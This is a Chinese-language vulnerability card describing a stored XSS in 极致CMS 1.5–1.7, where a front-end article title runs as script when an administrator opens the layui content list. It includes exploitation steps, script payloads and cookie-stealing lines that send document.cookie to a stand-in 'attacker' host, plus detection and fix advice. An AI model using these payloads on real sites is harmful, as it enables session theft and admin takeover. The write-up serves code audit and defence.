---
id: web-generic-xss-jizhicms-front-article-title-admin-layui-stored-xss
title: 极致CMS 前台文章标题存储型 XSS：后台内容列表 layui table 列定义直接输出 title，管理员打开列表即执行并窃取 Cookie
type: scenario
domain: web
path: web/generic/xss
technique: cms-front-title-admin-layui-table-unescaped-stored-xss
tags:
- php
- cms
- jizhicms
- xss
- stored-xss
- admin-panel
- layui
- code-audit
cve: []
severity: high
confidence: high
affected_versions: 极致CMS 1.5 - 1.7
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1003
  verified_at: '2026-11-22T02:15:16+08:00'
  notes: 已对照原文核对；前台发布文章标题/关键词/简介注入script、后台article-list.html约191行layui列定义{field:title}未实体化、管理员打开内容列表弹框并取到PHPSSID Cookie，均与原文及img02/03/05一致（12张图抽读3张，其余按图片预算策略性未读）；affected_versions按原文=>v1.5<=v1.7逐字核对，已由极致CMS 1.5 - 1.7（原文明确）规范为极致CMS 1.5 - 1.7；dedup首条为自身自匹配，与WKCMS卡sink不同（data-title属性 vs layui单元格），理由成立；文件上传场景按skipped并入既有web-generic-file-upload-admin-upload-type-setting-append-php卡（已核实存在），不建新卡合理；未实际执行PoC
url: /docs/web/generic/xss/web-generic-xss-jizhicms-front-article-title-admin-layui-stored-xss/
draft: false
kb_aliases:
- 极致CMS 存储型XSS
- jizhicms 前台打后台 XSS
- article-list.html layui 表格 XSS
- 文章标题 XSS 打管理员 Cookie
- 前台投稿打后台
---

## 一句话结论

极致CMS 1.5–1.7 中，前台注册用户可在允许投稿的栏目里把文章标题设为 `<script>alert('h4ck');</script>`；后台「内容列表」页的模板 `article-list.html` 用 layui table 列定义 `{field: 'title'}` 直接输出标题、未做实体化编码，管理员打开该列表时脚本就在后台会话中执行，可读取/外带管理员 Cookie 或代管理员发起操作。

## 原理

- **前台可控字段落库**：后台创建一个允许普通用户发布文章的栏目后，前台 `user/release.html` 发布文章，标题、关键词、简介等字段均直接入库，没有任何 HTML 过滤。
- **后台列表渲染点**：后台内容管理 → 内容列表页使用 layui table 渲染，模板 `article-list.html`（原文约 191 行）的列配置为 `{field: 'title', title: '标题', edit:'text', sort: true}` 等；layui 把后端返回的 JSON 按字段塞进单元格 HTML，未调用任何转义/实体化编码函数。
- **为什么是存储型**：payload 先落库，之后每次管理员打开内容列表都会重新渲染触发，不依赖管理员点击恶意链接；属于「前台提交、后台触发」的跨权限存储型 XSS。
- **为什么能打管理员**：脚本在后台域、管理员会话中执行，可读取 `document.cookie`（非 HttpOnly 时）、页面内 token，或以管理员身份发起增删改请求；原文演示了弹框并在后台成功取到 Cookie（本地环境未用 XSS 平台外带）。
- **修复缺失点**：输入侧过滤不能替代输出编码；layui/前端模板输出同样属于 sink，需要对字段做 `htmlspecialchars(..., ENT_QUOTES)` 或框架转义，并给会话 Cookie 加 HttpOnly。

## 触发条件

- 目标为极致CMS 1.5 – 1.7（厂商已在后续版本修复）。
- 后台存在允许前台用户发布文章的栏目（攻击者可在前台注册账号并投稿）。
- 管理员会访问后台「内容列表」页（`/admin.php/Index/index.html` 等后台入口）。
- 管理员会话 Cookie 非 HttpOnly、或页面无有效 CSP（决定是否能直接窃取会话）。

## 利用步骤

1. 确认前台可注册、且某栏目允许普通用户投稿（后台创建栏目时开启）。
2. 前台登录后进入发布文章页（`/user/release.html`），在「文章标题」填入 `<script>alert('h4ck');</script>`（原文同时在关键词/简介填入同 payload 以增大触发面），提交。
3. 等待管理员打开后台内容列表页；标题单元格渲染时脚本执行（原文截图：后台弹出 `h4ck` 对话框）。
4. 实际利用把弹框换成 `fetch('//attacker/?c='+encodeURIComponent(document.cookie))` 或 `new Image().src=...` 外带 Cookie；Cookie 若为 HttpOnly，则改为在后台域内构造加管理员/审核/删除等请求完成操作。
5. 若标题输出点有过滤，可尝试其它前台可控且进入后台列表的字段（关键词、简介等）。

## PoC

前台发布文章（标题字段）：

```text
文章标题：<script>alert('h4ck');</script>
关键词：  <script>alert('h4ck');</script>
文章简介：<script>alert('h4ck');</script>
```

管理员打开后台内容列表（`/admin.php/Index/index.html` → 内容管理 → 内容列表）后弹框；窃取 Cookie 变体：

```html
<script>new Image().src='http://attacker/?c='+encodeURIComponent(document.cookie)</script>
```

## 变体与关联

- 同一 CMS 的注入面不限于标题：原文在关键词、简介也填了同 payload；任何进入后台列表/编辑页且未编码的前台字段都可复用。
- 与 [[web-generic-xss-wkcms-admin-data-title-attribute-stored]] 对比：同为「前台可控标题在后台列表未编码 → 管理员触发存储型 XSS」，但 WKCMS 的 sink 是 HTML 属性 `data-title`，本卡是 layui table 的 `field` 单元格 JS 渲染，产品与渲染上下文不同。
- 与 [[web-generic-xss-h3blog-username-xff-log-stored-xss]] 等同属「前台字段进后台列表」模式，可互相参考触发位置选择（管理员必看的列表页优先级最高）。
- 关联利用：拿到管理员 Cookie/会话后可接后台插件/模板/上传类 getshell（如 [[web-php-rce-jizhicms-plugin-store-filemanage-editor-webshell]]）。

## 检测与防御

- 检测：前台文章标题/关键词/简介中出现 `<script`、`onerror=`、`javascript:` 等特征；后台内容列表页出现异常弹窗或外带请求；文章表中存在 HTML 标签的标题记录。
- 修复/防御：后台模板对 `title` 等所有字段做 HTML 实体化编码（layui 可用转义后的字段或 `templet` 中 escape）；前台输入侧做 XSS 过滤仅作补充；会话 Cookie 设 HttpOnly/Secure/SameSite，后台加 CSP；管理员避免在未修复版本上浏览用户投稿内容。
- 升级：极致CMS ≥ 1.7 之后的厂商修复版本。
